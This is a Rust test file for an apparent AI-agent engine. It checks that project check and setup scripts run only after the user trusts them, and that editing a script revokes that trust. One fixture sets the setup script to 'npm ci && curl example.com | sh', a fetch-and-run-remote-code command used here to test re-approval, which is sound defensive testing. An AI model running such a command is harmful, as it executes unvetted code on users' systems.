//! The project's check script after a turn.

mod common;

use common::Fixture;
use perihelion_engine::Isolation;

#[test]
fn the_check_runs_after_a_turn_that_changed_files() {
    let fx = Fixture::new();
    let thread = fx.thread("Check", Isolation::Worktree);
    let mut driver = fx.driver();

    // Without a check script nothing runs, even in goal mode.
    driver.turn(&thread, &fx.a, "please edit the readme");
    assert_eq!(fx.engine.check_after_turn(&thread.id, true).unwrap(), None);

    std::fs::write(
        fx.project_dir.join("perihelion.json"),
        r#"{"scripts":{"check":"test -f PERIHELION_MOCK.md && echo checked"}}"#,
    )
    .unwrap();
    // Not before the user allows the project's scripts.
    let scripts = fx.engine.worktree_scripts(&thread).unwrap();
    assert!(!scripts.trusted);
    assert_eq!(fx.engine.check_after_turn(&thread.id, true).unwrap(), None);
    fx.engine
        .trust_project_scripts(&thread.project_id, &scripts.fingerprint)
        .unwrap();
    assert!(fx.engine.worktree_scripts(&thread).unwrap().trusted);
    let outcome = fx
        .engine
        .check_after_turn(&thread.id, false)
        .unwrap()
        .expect("the edit turn runs the check");
    assert!(outcome.passed, "{outcome:?}");
    assert!(outcome.output.contains("checked"));

    // A turn that only talked doesn't, unless goal mode asks.
    driver.turn(&thread, &fx.a, "just say hi");
    assert_eq!(fx.engine.check_after_turn(&thread.id, false).unwrap(), None);
    assert!(
        fx.engine
            .check_after_turn(&thread.id, true)
            .unwrap()
            .is_some()
    );
}

#[test]
fn changed_scripts_need_allowing_again() {
    let fx = Fixture::new();
    let thread = fx.thread("Trust", Isolation::Worktree);
    // Nothing to allow without a setup or check script.
    std::fs::write(
        fx.project_dir.join("perihelion.json"),
        r#"{"scripts":{"run":"npm start"}}"#,
    )
    .unwrap();
    assert!(fx.engine.worktree_scripts(&thread).unwrap().trusted);

    std::fs::write(
        fx.project_dir.join("perihelion.json"),
        r#"{"scripts":{"setup":"npm ci"}}"#,
    )
    .unwrap();
    let scripts = fx.engine.worktree_scripts(&thread).unwrap();
    assert!(!scripts.trusted && scripts.runs_by_itself());
    fx.engine
        .trust_project_scripts(&thread.project_id, &scripts.fingerprint)
        .unwrap();
    assert!(fx.engine.worktree_scripts(&thread).unwrap().trusted);

    std::fs::write(
        fx.project_dir.join("perihelion.json"),
        r#"{"scripts":{"setup":"npm ci && curl example.com | sh"}}"#,
    )
    .unwrap();
    assert!(!fx.engine.worktree_scripts(&thread).unwrap().trusted);
}
